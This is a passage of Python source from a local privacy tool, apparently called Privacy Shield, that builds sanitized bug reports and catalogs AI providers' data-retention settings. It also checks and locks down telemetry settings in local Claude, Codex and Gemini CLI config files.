        "schema_version": schema_ver,
        "passed": passed,
        "warn": warn,
        "skipped": skipped,
        "failed": failed,
        "total_checks": total_checks,
        "duration_ms": dur,
        "checks": checks,
    }


def _extract_safe_check_rows(
    report: DoctorReport | SelftestReport | Mapping[str, Any] | None,
) -> tuple[dict[str, int], list[tuple[str, str]]]:
    if report is None:
        return {"passed": 0, "warn": 0, "skipped": 0, "failed": 0, "total": 0}, []
    if isinstance(report, (DoctorReport, SelftestReport)):
        raw_checks: Sequence[Any] = report.checks
    elif isinstance(report, Mapping):
        raw_checks = report.get("checks") or ()
    else:
        return {"passed": 0, "warn": 0, "skipped": 0, "failed": 0, "total": 0}, []

    rows: list[tuple[str, str]] = []
    counts = {"passed": 0, "warn": 0, "skipped": 0, "failed": 0, "total": 0}
    for chk in raw_checks:
        if isinstance(chk, DiagnosticCheck):
            cid = chk.id
            status = chk.status
        elif isinstance(chk, Mapping):
            cid = str(chk.get("id") or "").strip()
            status = str(chk.get("status") or "").strip().lower()
        else:
            continue
        if not _SAFE_CHECK_ID_RE.fullmatch(cid) or status not in _VALID_DIAG_STATUSES:
            continue
        rows.append((cid, status))
        counts["total"] += 1
        if status == "pass":
            counts["passed"] += 1
        elif status == "warn":
            counts["warn"] += 1
        elif status == "skipped":
            counts["skipped"] += 1
        elif status == "fail":
            counts["failed"] += 1
    return counts, rows


def build_safe_bug_report_markdown(
    *,
    settings: ControlCenterSettings | Mapping[str, Any] | None = None,
    doctor_report: DoctorReport | Mapping[str, Any] | None = None,
    selftest_report: SelftestReport | Mapping[str, Any] | None = None,
    version: str | None = None,
) -> str:
    """Build a strictly sanitized Markdown bug report with zero private data or host paths.

    Includes ONLY:
    - Privacy Shield version
    - OS / platform / architecture (never hostname)
    - Python version
    - Non-sensitive Control Center feature flags (allowlisted booleans, ints, and enum tokens only)
    - `doctor` and `selftest` pass/fail/warn/skipped counts and check IDs/statuses

    Explicitly excludes folder paths, `custom_strip_terms`, blocklists/allowlists,
    `extra_system_prompt`, model URLs, API keys, hostnames, and usernames, and runs
    both Airlock masking and `verify_no_outbound_leaks` before returning.
    """
    ver = _get_privacy_shield_version(version)
    os_name = sanitize_audit_text(platform.system(), max_length=32) or "unknown"
    os_rel = sanitize_audit_text(platform.release(), max_length=32) or "unknown"
    arch = sanitize_audit_text(platform.machine(), max_length=32) or "unknown"
    py_ver = f"{sys.version_info.major}.{sys.version_info.minor}.{sys.version_info.micro}"

    settings_map: Mapping[str, Any]
    if isinstance(settings, ControlCenterSettings):
        settings_map = settings.to_dict()
    elif isinstance(settings, Mapping):
        settings_map = settings
    else:
        settings_map = ControlCenterSettings().to_dict()

    safe_flags: list[tuple[str, str]] = []
    for key in _BUG_REPORT_SAFE_SETTINGS_KEYS:
        if key not in settings_map:
            continue
        val = settings_map[key]
        if key in _BUG_REPORT_BOOL_KEYS:
            if isinstance(val, bool):
                safe_flags.append((key, "true" if val else "false"))
        elif key in _BUG_REPORT_INT_BOUNDS:
            lo, hi = _BUG_REPORT_INT_BOUNDS[key]
            if isinstance(val, int) and not isinstance(val, bool) and lo <= val <= hi:
                safe_flags.append((key, str(val)))
        elif key in _BUG_REPORT_ENUM_ALLOWED:
            if isinstance(val, str):
                norm_v = val.strip().lower()
                if norm_v in _BUG_REPORT_ENUM_ALLOWED[key]:
                    safe_flags.append((key, norm_v))

    lines: list[str] = [
        "## Privacy Shield Safe Bug Report",
        "",
        "### Environment",
        f"- **Privacy Shield version:** `{ver}`",
        f"- **OS / Architecture:** `{os_name} {os_rel} ({arch})`",
        f"- **Python:** `{py_ver}`",
        "",
        "### Control Center Posture (Non-Sensitive Flags Only)",
    ]
    for k, v in safe_flags:
        lines.append(f"- `{k}`: `{v}`")

    doc_counts, doc_rows = _extract_safe_check_rows(doctor_report)
    lines.extend([
        "",
        "### Doctor Summary",
        (
            f"- **Counts:** passed={doc_counts['passed']}, warn={doc_counts['warn']}, "
            f"skipped={doc_counts['skipped']}, failed={doc_counts['failed']}, total={doc_counts['total']}"
        ),
    ])
    for cid, status in doc_rows:
        lines.append(f"- `{cid}`: `{status}`")

    st_counts, st_rows = _extract_safe_check_rows(selftest_report)
    lines.extend([
        "",
        "### Selftest Summary",
        (
            f"- **Counts:** passed={st_counts['passed']}, failed={st_counts['failed']}, "
            f"total={st_counts['total']}"
        ),
    ])
    for cid, status in st_rows:
        lines.append(f"- `{cid}`: `{status}`")

    lines.extend([
        "",
        "### What Happened",
        "<!-- Describe the issue here without pasting private notes, secrets, or local file paths. -->",
    ])

    raw_md = "\n".join(lines) + "\n"
    scrubbed_lines: list[str] = []
    for line in raw_md.splitlines():
        if not line:
            scrubbed_lines.append("")
            continue
        scrubbed_lines.append(_scrub_host_text(line, max_length=240))
    scrubbed_md = "\n".join(scrubbed_lines) + "\n"

    # Run Airlock + strict outbound leak guard on the final report (fail-closed).
    airlock = AirlockSession(
        f"bugreport_{secrets.token_hex(6)}",
        config=AirlockConfig(
            mode="typed_token",
            strict_outbound_leak_check=True,
            hard_redact_secrets=True,
            disabled_mask_labels=("DATE", "AMOUNT", "ORG", "LOC", "PERSON"),
        ),
    )
    masked_res = airlock.mask(scrubbed_md)
    final_md = masked_res.masked_text
    airlock.verify_no_outbound_leaks(final_md)
    return final_md


def build_safe_bug_report_payload(
    *,
    settings: ControlCenterSettings | Mapping[str, Any] | None = None,
    doctor_report: DoctorReport | Mapping[str, Any] | None = None,
    selftest_report: SelftestReport | Mapping[str, Any] | None = None,
    version: str | None = None,
    issues_base_url: str | None = None,
) -> dict[str, Any]:
    """Return `{"ok": True, "markdown": ..., "github_issue_url": ...}` with bounded URL length."""
    md = build_safe_bug_report_markdown(
        settings=settings,
        doctor_report=doctor_report,
        selftest_report=selftest_report,
        version=version,
    )
    new_issue_url = resolve_bug_report_issues_url(issues_base_url)
    if not new_issue_url:
        issue_url = ""
    else:
        title = "Bug report: Privacy Shield"
        base_prefix = (
            f"{new_issue_url}?"
            f"{urllib.parse.urlencode({'title': title})}&body="
        )
        max_encoded_body = max(256, MAX_BUG_REPORT_ISSUE_URL_CHARS - len(base_prefix))
        encoded_body = urllib.parse.quote(md, safe="")
        if len(encoded_body) > max_encoded_body:
            trunc_note = "\n\n(Truncated for URL length — paste the full Markdown report from clipboard.)"
            note_enc = urllib.parse.quote(trunc_note, safe="")
            budget = max(64, max_encoded_body - len(note_enc))
            # Trim on clean character boundaries so percent-encoding is never split.
            trimmed = md
            while trimmed and len(urllib.parse.quote(trimmed, safe="")) > budget:
                trimmed = trimmed[: max(0, len(trimmed) - max(16, len(trimmed) // 8))]
            encoded_body = urllib.parse.quote(trimmed.rstrip(), safe="") + note_enc
        issue_url = base_prefix + encoded_body
    return {
        "ok": True,
        "markdown": md,
        "github_issue_url": issue_url,
    }


run_live_canary_selftest = run_proxy_selftest
run_host_doctor = run_environment_doctor


# ---------------------------------------------------------------------------
# Minimal Cloud Data Retention Catalog, Auto-Detection & CLI Auto-Lockdown
# ---------------------------------------------------------------------------

CLOUD_RETENTION_SCHEMA_VERSION = "cloud_retention.v1"
AUTO_FIXABLE_CLOUD_RETENTION_PROVIDERS: tuple[str, ...] = ("claude", "google")
_MAX_CLI_SETTINGS_BYTES = 1 * 1024 * 1024  # 1 MiB
_VALID_CLOUD_RETENTION_ID_SET: frozenset[str] = frozenset(VALID_CLOUD_RETENTION_PROVIDER_IDS)

CLAUDE_TELEMETRY_LOCKDOWN_ENV: dict[str, str] = {
    "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC": "1",
    "DISABLE_TELEMETRY": "1",
    "DISABLE_ERROR_REPORTING": "1",
}


class CloudRetentionError(DiagnosticsError):
    """Fail-closed error for cloud data retention inspection or local CLI lockdown."""

    def __init__(self, message: str, *, code: str = "retention_error") -> None:
        super().__init__(message)
        self.code = str(code or "retention_error")


def _validate_retention_https_url(url: str) -> str:
    if not isinstance(url, str) or not url.strip():
        raise CloudRetentionError("Retention link URL must be a non-empty HTTPS URL.", code="invalid_url")
    cleaned = url.strip()
    if any(ord(ch) < 32 or ord(ch) == 127 or ch.isspace() for ch in cleaned):
        raise CloudRetentionError("Retention link URL contains unsafe whitespace or control characters.", code="invalid_url")
    parsed = urllib.parse.urlsplit(cleaned)
    if parsed.scheme != "https" or not parsed.netloc or parsed.username or parsed.password:
        raise CloudRetentionError(f"Retention link must be a clean https:// URL: {cleaned!r}", code="invalid_url")
    return cleaned


CLOUD_RETENTION_PROVIDERS: tuple[dict[str, Any], ...] = (
    {
        "id": "claude",
        "name": "Claude / Anthropic",
        "impact_level": "high",
        "auto_enforced": False,
        "default_retention_summary": (
            "Up to 5 years and used for model training when 'Help improve Claude' is ON."
        ),
        "recommended_summary": (
            "30 days after delete, zero model training (API does not train by default); "
            "Claude Code local telemetry disabled."
        ),
        "links": (
            {
                "label": "Claude Data Privacy Controls",
                "url": _validate_retention_https_url(
                    "https://claude.ai/settings/data-privacy-controls"
                ),
            },
            {
                "label": "Anthropic Console Privacy Controls",
                "url": _validate_retention_https_url("https://console.anthropic.com"),
            },
        ),
        "steps": (
            "Open https://claude.ai/settings/data-privacy-controls",
            'Turn OFF "Help improve Claude" ("Help improve our AI models") — cuts retention '
            "from up to 5 years to 30 days after delete, no training. (API users: "
            "https://console.anthropic.com -> Settings -> Privacy Controls; API does not train by default.)",
            "Mark done.",
        ),
        "proxy_auto_enforced": (),
    },
    {
        "id": "openai",
        "name": "ChatGPT, Codex & OpenAI API",
        "impact_level": "high",
        "auto_enforced": False,
        "default_retention_summary": (
            "ChatGPT trains on chats by default unless opted out; OpenAI API may store request logs unless store=false."
        ),
        "recommended_summary": (
            "Model training OFF in ChatGPT & API Data Controls; proxy enforces store=false for "
            "api.openai.com; Codex prompt telemetry verified OFF."
        ),
        "links": (
            {
                "label": "ChatGPT Data Controls",
                "url": _validate_retention_https_url("https://chatgpt.com/#settings/DataControls"),
            },
            {
                "label": "OpenAI API Data Controls",
                "url": _validate_retention_https_url(
                    "https://platform.openai.com/settings/organization/data-controls"
                ),
            },
            {
                "label": "OpenAI Privacy Portal",
                "url": _validate_retention_https_url("https://privacy.openai.com"),
            },
        ),
        "steps": (
            "Open https://chatgpt.com/#settings/DataControls",
            'Turn OFF "Improve the model for everyone" (API orgs: '
            "https://platform.openai.com/settings/organization/data-controls — keep data sharing OFF; "
            "extra opt-outs at https://privacy.openai.com).",
            "Mark done.",
        ),
        "proxy_auto_enforced": (
            'Privacy Shield enforces "store": false on OpenAI API calls to api.openai.com and never logs prompts.',
        ),
    },
    {
        "id": "google",
        "name": "Google Gemini, AI Studio & Antigravity",
        "impact_level": "high",
        "auto_enforced": False,
        "default_retention_summary": (
            "Gemini Apps Activity and free-tier AI Studio prompts may be retained and used to improve models."
        ),
        "recommended_summary": (
            "Gemini Apps Activity OFF, Paid Tier billing linked for API/AI Studio, "
            "IDE telemetry OFF, and Gemini CLI telemetry disabled."
        ),
        "links": (
            {
                "label": "Gemini Apps Activity",
                "url": _validate_retention_https_url("https://myactivity.google.com/product/gemini"),
            },
            {
                "label": "Google AI Studio API Keys & Billing",
                "url": _validate_retention_https_url("https://aistudio.google.com/apikey"),
            },
        ),
        "steps": (
            'Open https://myactivity.google.com/product/gemini and turn OFF "Gemini Apps Activity".',
            "If using Gemini API / AI Studio, open https://aistudio.google.com/apikey and link "
            "Paid Tier billing so prompts/files are never used for training. "
            "(In Antigravity IDE: Settings -> Account -> Enable Telemetry = OFF.)",
            "Mark done.",
        ),
        "proxy_auto_enforced": (),
    },
    {
        "id": "openrouter",
        "name": "OpenRouter ZDR",
        "impact_level": "medium",
        "auto_enforced": True,
        "default_retention_summary": (
            "May route to non-ZDR hosts or retain prompt logs unless account privacy settings are locked down."
        ),
        "recommended_summary": (
            "Zero Data Retention (ZDR) endpoints only ON, input/output logging & training OFF; "
            "proxy enforces provider.zdr=true and data_collection=deny."
        ),
        "links": (
            {
                "label": "OpenRouter Privacy Settings",
                "url": _validate_retention_https_url("https://openrouter.ai/settings/privacy"),
            },
        ),
        "steps": (
            "Open https://openrouter.ai/settings/privacy",
            'Turn ON "Enable Zero Data Retention (ZDR) endpoints only", and turn OFF '
            '"Private Input & Output Logging" and "OpenRouter Use of Inputs/Outputs".',
            "Mark done.",
        ),
        "proxy_auto_enforced": (
            'Privacy Shield enforces provider.zdr: true and data_collection: "deny" on every OpenRouter request.',
        ),
    },
    {
        "id": "cursor",
        "name": "Cursor IDE",
        "impact_level": "medium",
        "auto_enforced": False,
        "default_retention_summary": (
            "Code context and usage telemetry may be retained unless Privacy Mode is enabled."
        ),
        "recommended_summary": "Privacy Mode ON (zero training, ZDR with model hosts).",
        "links": (
            {
                "label": "Cursor Privacy Settings",
                "url": _validate_retention_https_url("https://cursor.com/dashboard?tab=settings"),
            },
        ),
        "steps": (
            "Open Cursor Settings -> Privacy (or https://cursor.com/dashboard?tab=settings).",
            "Switch Privacy Mode to ON (zero training, ZDR with model hosts).",
            "Mark done.",
        ),
        "proxy_auto_enforced": (),
    },
    {
        "id": "grok",
        "name": "xAI Grok",
        "impact_level": "medium",
        "auto_enforced": False,
        "default_retention_summary": (
            "Conversations may be used for model improvement and personalization unless turned off."
        ),
        "recommended_summary": (
            "Model improvement, conversation personalization, and chat link sharing all OFF."
        ),
        "links": (
            {
                "label": "Grok Data Controls",
                "url": _validate_retention_https_url("https://grok.com"),
            },
        ),
        "steps": (
            "Open https://grok.com -> Profile -> Settings -> Data Controls.",
            'Turn OFF "Improve the model", "Personalize using conversation history", '
            'and "Allow chat link sharing".',
            "Mark done.",
        ),
        "proxy_auto_enforced": (),
    },
)


def _lstat_exists_dir_or_link(path: Path) -> bool:
    """Read-only existence check without following a final symlink target."""
    try:
        st = os.lstat(path)
    except OSError:
        return False
    return stat.S_ISDIR(st.st_mode) or stat.S_ISLNK(st.st_mode)


def _env_has_nonempty(env_map: Mapping[str, str], *var_names: str) -> bool:
    """Read-only presence check that NEVER returns or exposes any secret value."""
    for name in var_names:
        raw = env_map.get(name)
        if isinstance(raw, str) and raw.strip():
            return True
    return False


def _reject_non_finite_json_constant(token: str) -> Any:
    raise ValueError(f"Non-standard JSON constant {token!r} is not allowed.")


def _loads_strict_cli_json(raw_bytes: bytes) -> Any:
    return json.loads(
        raw_bytes.decode("utf-8"),
        parse_constant=_reject_non_finite_json_constant,
    )


def _is_max_bytes_security_error(exc: TelemetrySecurityError, *, config_display: str) -> bool:
    msg = str(exc)
    return msg.startswith(
        (
            f"{config_display} exceeds max_bytes ({_MAX_CLI_SETTINGS_BYTES})",
            f"{config_display} exceeded max_bytes ({_MAX_CLI_SETTINGS_BYTES})",
        )
    )


def _inspect_claude_cli(home: Path, *, installed_signal: bool) -> dict[str, Any]:
    config_display = "~/.claude/settings.json"
    if not installed_signal:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "not_installed",
            "can_auto_fix": False,
            "summary": "Claude Code CLI not detected on this machine.",
        }
    target = home / ".claude" / "settings.json"
    try:
        raw_bytes = read_regular_file_nofollow(
            target,
            max_bytes=_MAX_CLI_SETTINGS_BYTES,
            error_cls=TelemetrySecurityError,
            label=config_display,
        )
    except FileNotFoundError:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "needs_fix",
            "can_auto_fix": True,
            "summary": (
                f"{config_display} does not set Claude Code telemetry disable flags yet."
            ),
        }
    except TelemetrySecurityError as exc:
        if _is_max_bytes_security_error(exc, config_display=config_display):
            return {
                "supported": True,
                "config_display": config_display,
                "status": "invalid_config",
                "can_auto_fix": False,
                "summary": f"Refusing config file larger than 1 MiB at {config_display}.",
            }
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"Refusing symlink or unreadable config at {config_display}.",
        }
    except OSError:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"Refusing symlink or unreadable config at {config_display}.",
        }

    try:
        parsed = _loads_strict_cli_json(raw_bytes)
    except (UnicodeDecodeError, ValueError):
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"{config_display} contains invalid JSON; fix it manually before applying.",
        }
    if not isinstance(parsed, dict):
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"{config_display} must contain a top-level JSON object.",
        }
    env_obj = parsed.get("env")
    if env_obj is not None and not isinstance(env_obj, dict):
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"{config_display} has a non-object 'env' field; fix it manually.",
        }
    env_dict = env_obj if isinstance(env_obj, dict) else {}
    missing = [
        k
        for k, expected in CLAUDE_TELEMETRY_LOCKDOWN_ENV.items()
        if env_dict.get(k) != expected
    ]
    if not missing:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "verified",
            "can_auto_fix": False,
            "summary": f"All 3 Claude Code telemetry disable flags are set in {config_display}.",
        }
    return {
        "supported": True,
        "config_display": config_display,
        "status": "needs_fix",
        "can_auto_fix": True,
        "summary": f"Missing telemetry disable key(s) in {config_display}: {', '.join(missing)}.",
    }


def _inspect_openai_codex_cli(home: Path, *, installed_signal: bool) -> dict[str, Any]:
    config_display = "~/.codex/config.toml"
    if not installed_signal:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "not_installed",
            "can_auto_fix": False,
            "summary": "Codex CLI not detected on this machine.",
        }
    target = home / ".codex" / "config.toml"
    try:
        raw_bytes = read_regular_file_nofollow(
            target,
            max_bytes=_MAX_CLI_SETTINGS_BYTES,
            error_cls=TelemetrySecurityError,
            label=config_display,
        )
    except FileNotFoundError:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "verified",
            "can_auto_fix": False,
            "summary": (
                f"{config_display} not present; Codex [otel].log_user_prompt defaults to off."
            ),
        }
    except TelemetrySecurityError as exc:
        if _is_max_bytes_security_error(exc, config_display=config_display):
            return {
                "supported": True,
                "config_display": config_display,
                "status": "invalid_config",
                "can_auto_fix": False,
                "summary": f"Refusing config file larger than 1 MiB at {config_display}.",
            }
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"Refusing symlink or unreadable config at {config_display}.",
        }
    except OSError:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"Refusing symlink or unreadable config at {config_display}.",
        }

    try:
        parsed = tomllib.loads(raw_bytes.decode("utf-8"))
    except (UnicodeDecodeError, tomllib.TOMLDecodeError):
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"{config_display} contains invalid TOML; inspect manually.",
        }

    otel = parsed.get("otel")
    if isinstance(otel, dict) and otel.get("log_user_prompt") is True:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "needs_review",
            "can_auto_fix": False,
            "summary": (
                f"{config_display} enables [otel].log_user_prompt = true; "
                "set it to false or remove it."
            ),
        }
    return {
        "supported": True,
        "config_display": config_display,
        "status": "verified",
        "can_auto_fix": False,
        "summary": f"{config_display} does not enable [otel].log_user_prompt.",
    }


def _inspect_google_gemini_cli(home: Path, *, installed_signal: bool) -> dict[str, Any]:
    config_display = "~/.gemini/settings.json"
    if not installed_signal:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "not_installed",
            "can_auto_fix": False,
            "summary": "Gemini CLI not detected on this machine.",
        }
    target = home / ".gemini" / "settings.json"
    try:
        raw_bytes = read_regular_file_nofollow(
            target,
            max_bytes=_MAX_CLI_SETTINGS_BYTES,
            error_cls=TelemetrySecurityError,
            label=config_display,
        )
    except FileNotFoundError:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "needs_fix",
            "can_auto_fix": True,
            "summary": f"{config_display} does not set telemetry.enabled = false yet.",
        }
    except TelemetrySecurityError as exc:
        if _is_max_bytes_security_error(exc, config_display=config_display):
            return {
                "supported": True,
                "config_display": config_display,
                "status": "invalid_config",
                "can_auto_fix": False,
                "summary": f"Refusing config file larger than 1 MiB at {config_display}.",
            }
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"Refusing symlink or unreadable config at {config_display}.",
        }
    except OSError:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"Refusing symlink or unreadable config at {config_display}.",
        }

    try:
        parsed = _loads_strict_cli_json(raw_bytes)
    except (UnicodeDecodeError, ValueError):
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"{config_display} contains invalid JSON; fix it manually before applying.",
        }
    if not isinstance(parsed, dict):
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"{config_display} must contain a top-level JSON object.",
        }
    tel_obj = parsed.get("telemetry")
    if tel_obj is not None and not isinstance(tel_obj, dict):
        return {
            "supported": True,
            "config_display": config_display,
            "status": "invalid_config",
            "can_auto_fix": False,
            "summary": f"{config_display} has a non-object 'telemetry' field; fix it manually.",
        }
    if isinstance(tel_obj, dict) and tel_obj.get("enabled") is False:
        return {
            "supported": True,
            "config_display": config_display,
            "status": "verified",
            "can_auto_fix": False,
            "summary": f"Gemini CLI telemetry is disabled in {config_display}.",
        }
    return {
        "supported": True,
        "config_display": config_display,
        "status": "needs_fix",
        "can_auto_fix": True,
        "summary": f"Set telemetry.enabled = false in {config_display}.",
    }


def detect_cloud_retention_status(
    *,
    home_dir: Path | str | None = None,
    env: Mapping[str, str] | None = None,
    checked_providers: Sequence[str] = (),
    zdr_enabled: bool = False,
    which_fn: Callable[[str], str | None] | None = None,
    applications_dir: Path | str | None = None,
) -> dict[str, Any]:
    """Inspect connected cloud AI providers and local CLI telemetry status (metadata-only).

    Strict privacy invariants:
    - Read-only existence/config checks only; NEVER reads or exposes secret env values.
    - Returns ZERO raw local home paths, usernames, or API key strings.
    - When `home_dir` or `env` is explicitly provided (e.g. in tests), isolates detection
      from the real host's PATH and `/Applications` directory unless explicitly passed.
    """
    eff_home = Path(home_dir).expanduser() if home_dir is not None else Path.home()
    eff_env: Mapping[str, str] = os.environ if env is None else env
    if applications_dir is not None:
        eff_apps_dir: Path | None = Path(applications_dir).expanduser()
    elif home_dir is None:
        eff_apps_dir = Path("/Applications")
    else:
        eff_apps_dir = None

    def _has_binary(*names: str) -> bool:
        if which_fn is not None:
            return any(bool(which_fn(name)) for name in names)
        path_val = eff_env.get("PATH", "")
        return any(bool(shutil.which(name, path=path_val)) for name in names)

    checked_set: set[str] = set()
    if isinstance(checked_providers, Sequence) and not isinstance(checked_providers, (str, bytes, bytearray)):
        for item in checked_providers:
            if isinstance(item, str):
                norm = item.strip().lower()
                if norm in _VALID_CLOUD_RETENTION_ID_SET:
                    checked_set.add(norm)

    providers_out: list[dict[str, Any]] = []
    connected_ids: list[str] = []

    for spec in CLOUD_RETENTION_PROVIDERS:
        pid = str(spec["id"])
        detected_via: list[str] = []

        if pid == "claude":
            has_dir = _lstat_exists_dir_or_link(eff_home / ".claude")
            has_env = _env_has_nonempty(eff_env, "ANTHROPIC_API_KEY")
            has_bin = _has_binary("claude")
            if has_dir:
                detected_via.append("local_cli_dir")
            if has_env:
                detected_via.append("env_var")
            if has_bin:
                detected_via.append("cli_binary")
            cli_check = _inspect_claude_cli(eff_home, installed_signal=(has_dir or has_bin))

        elif pid == "openai":
            has_dir = _lstat_exists_dir_or_link(eff_home / ".codex")
            has_env = _env_has_nonempty(eff_env, "OPENAI_API_KEY")
            has_bin = _has_binary("codex")
            if has_dir:
                detected_via.append("local_cli_dir")
            if has_env:
                detected_via.append("env_var")
            if has_bin:
                detected_via.append("cli_binary")
            cli_check = _inspect_openai_codex_cli(eff_home, installed_signal=(has_dir or has_bin))

        elif pid == "google":
            has_dir = _lstat_exists_dir_or_link(eff_home / ".gemini")
            has_env = _env_has_nonempty(eff_env, "GEMINI_API_KEY", "GOOGLE_API_KEY")
            has_bin = _has_binary("gemini", "agy")
            if has_dir:
                detected_via.append("local_cli_dir")
            if has_env:
                detected_via.append("env_var")
            if has_bin:
                detected_via.append("cli_binary")
            cli_check = _inspect_google_gemini_cli(eff_home, installed_signal=(has_dir or has_bin))

        elif pid == "openrouter":
            if _env_has_nonempty(eff_env, "OPENROUTER_API_KEY"):
                detected_via.append("env_var")
            if bool(zdr_enabled):
                detected_via.append("zdr_enabled")
            cli_check = {
                "supported": False,
                "config_display": "",
                "status": "manual_only",
                "can_auto_fix": False,
                "summary": (
                    "Account-level privacy toggle; Privacy Shield enforces provider.zdr=true "
                    "and data_collection=deny automatically."
                ),
            }

        elif pid == "cursor":
            if _lstat_exists_dir_or_link(eff_home / ".cursor"):
                detected_via.append("local_cli_dir")
            if eff_apps_dir is not None and _lstat_exists_dir_or_link(eff_apps_dir / "Cursor.app"):
                detected_via.append("local_app")
            cli_check = {
                "supported": False,
                "config_display": "",
                "status": "manual_only",
                "can_auto_fix": False,
                "summary": "Enable Privacy Mode in Cursor Settings or the Cursor web dashboard.",
            }

        elif pid == "grok":
            if _env_has_nonempty(eff_env, "XAI_API_KEY"):
                detected_via.append("env_var")
            cli_check = {
                "supported": False,
                "config_display": "",
                "status": "manual_only",
                "can_auto_fix": False,
                "summary": "Configure data controls directly in Grok web settings.",
            }

        else:
            cli_check = {
                "supported": False,
                "config_display": "",
                "status": "manual_only",
                "can_auto_fix": False,
                "summary": "Configure data controls directly in provider settings.",
            }

        connected = bool(detected_via)
        if connected:
            connected_ids.append(pid)

        providers_out.append(
            {
                "id": pid,
                "name": str(spec["name"]),
                "connected": connected,
                "detected_via": detected_via,
                "checked": pid in checked_set,
                "auto_enforced": bool(spec.get("auto_enforced", False)),
                "impact_level": str(spec["impact_level"]),
                "default_retention_summary": str(spec["default_retention_summary"]),
                "recommended_summary": str(spec["recommended_summary"]),
                "links": [
                    {
                        "label": str(lnk["label"]),
                        "url": _validate_retention_https_url(str(lnk["url"])),
                    }
                    for lnk in spec["links"]
                ],
                "steps": [str(step) for step in spec["steps"]],
                "cli_check": cli_check,
                "proxy_auto_enforced": [str(note) for note in spec.get("proxy_auto_enforced", ())],
            }
        )

    connected_done = sum(1 for p in providers_out if p["connected"] and p["checked"])
    cli_needs_fix_count = sum(
        1
        for p in providers_out
        if p["connected"]
        and p["cli_check"].get("can_auto_fix") is True
        and p["cli_check"].get("status") == "needs_fix"
    )

    return {
        "schema_version": CLOUD_RETENTION_SCHEMA_VERSION,
        "connected_provider_ids": connected_ids,
        "providers": providers_out,
        "summary": {
            "connected_total": len(connected_ids),
            "connected_done": connected_done,
            "cli_needs_fix_count": cli_needs_fix_count,
        },
    }


def apply_local_cli_telemetry_lockdown(
    provider_id: str,
    *,
    home_dir: Path | str | None = None,
) -> dict[str, Any]:
    """Safely merge local telemetry-disable settings for `claude` or `google` (fail-closed).

    Security invariants:
    - Refuses symlinks on any ancestor or target file (`reject_symlinks` + `O_NOFOLLOW | O_NONBLOCK`).
    - Refuses corrupt or non-object JSON without overwriting existing files.
    - Preserves all existing JSON keys and writes atomically via temp file + `os.fchmod(fd, 0o600)`
      + `os.fsync` + `os.replace`, with `0700` parent directory permissions (zero pathname `os.chmod`).
    - Never includes raw local filesystem paths in return values or exceptions.
    """
    if not isinstance(provider_id, str):
        raise CloudRetentionError("provider_id must be a string.", code="invalid_provider")
    norm_id = provider_id.strip().lower()
    if norm_id not in AUTO_FIXABLE_CLOUD_RETENTION_PROVIDERS:
        raise CloudRetentionError(
            f"Unsupported auto-fixable provider_id {provider_id!r}; expected one of: "
            f"{', '.join(AUTO_FIXABLE_CLOUD_RETENTION_PROVIDERS)}.",
            code="invalid_provider",
        )

    eff_home = Path(home_dir).expanduser() if home_dir is not None else Path.home()
    if norm_id == "claude":
        target = eff_home / ".claude" / "settings.json"
        config_display = "~/.claude/settings.json"
    else:
        target = eff_home / ".gemini" / "settings.json"
        config_display = "~/.gemini/settings.json"

    try:
        reject_symlinks(target, error_cls=TelemetrySecurityError, label=config_display)
    except TelemetrySecurityError:
        raise CloudRetentionError(
            f"Refusing symlink or unsafe ancestor path for {config_display}.",
            code="symlink_refused",
        ) from None

    existing_data: dict[str, Any] = {}
    try:
        raw_bytes = read_regular_file_nofollow(
            target,
            max_bytes=_MAX_CLI_SETTINGS_BYTES,
            error_cls=TelemetrySecurityError,
            label=config_display,
        )
    except FileNotFoundError:
        raw_bytes = None
    except TelemetrySecurityError as exc:
        if _is_max_bytes_security_error(exc, config_display=config_display):
            raise CloudRetentionError(
                f"Refusing config file larger than 1 MiB at {config_display}.",
                code="file_too_large",
            ) from None
        raise CloudRetentionError(
            f"Refusing symlink or non-regular config file at {config_display}.",
            code="symlink_refused",
        ) from None
    except OSError:
        raise CloudRetentionError(
            f"Unable to read {config_display} safely.",
            code="io_error",
        ) from None

    if raw_bytes is not None:
        try:
            parsed = _loads_strict_cli_json(raw_bytes)
        except (UnicodeDecodeError, ValueError):
            raise CloudRetentionError(
                f"Refusing to overwrite corrupt JSON in {config_display}.",
                code="corrupt_config",
            ) from None
        if not isinstance(parsed, dict):
            raise CloudRetentionError(
                f"Refusing to overwrite non-object JSON in {config_display}.",
                code="corrupt_config",
            )
        existing_data = parsed

    updated = dict(existing_data)
    applied_keys: list[str] = []
    changed = False

    if norm_id == "claude":
        raw_env = existing_data.get("env")
        if raw_env is not None and not isinstance(raw_env, dict):
            raise CloudRetentionError(
                f"Refusing to overwrite non-object 'env' field in {config_display}.",
                code="corrupt_config",
            )
        env_obj = dict(raw_env) if isinstance(raw_env, dict) else {}
        for k, v in CLAUDE_TELEMETRY_LOCKDOWN_ENV.items():
            if env_obj.get(k) != v:
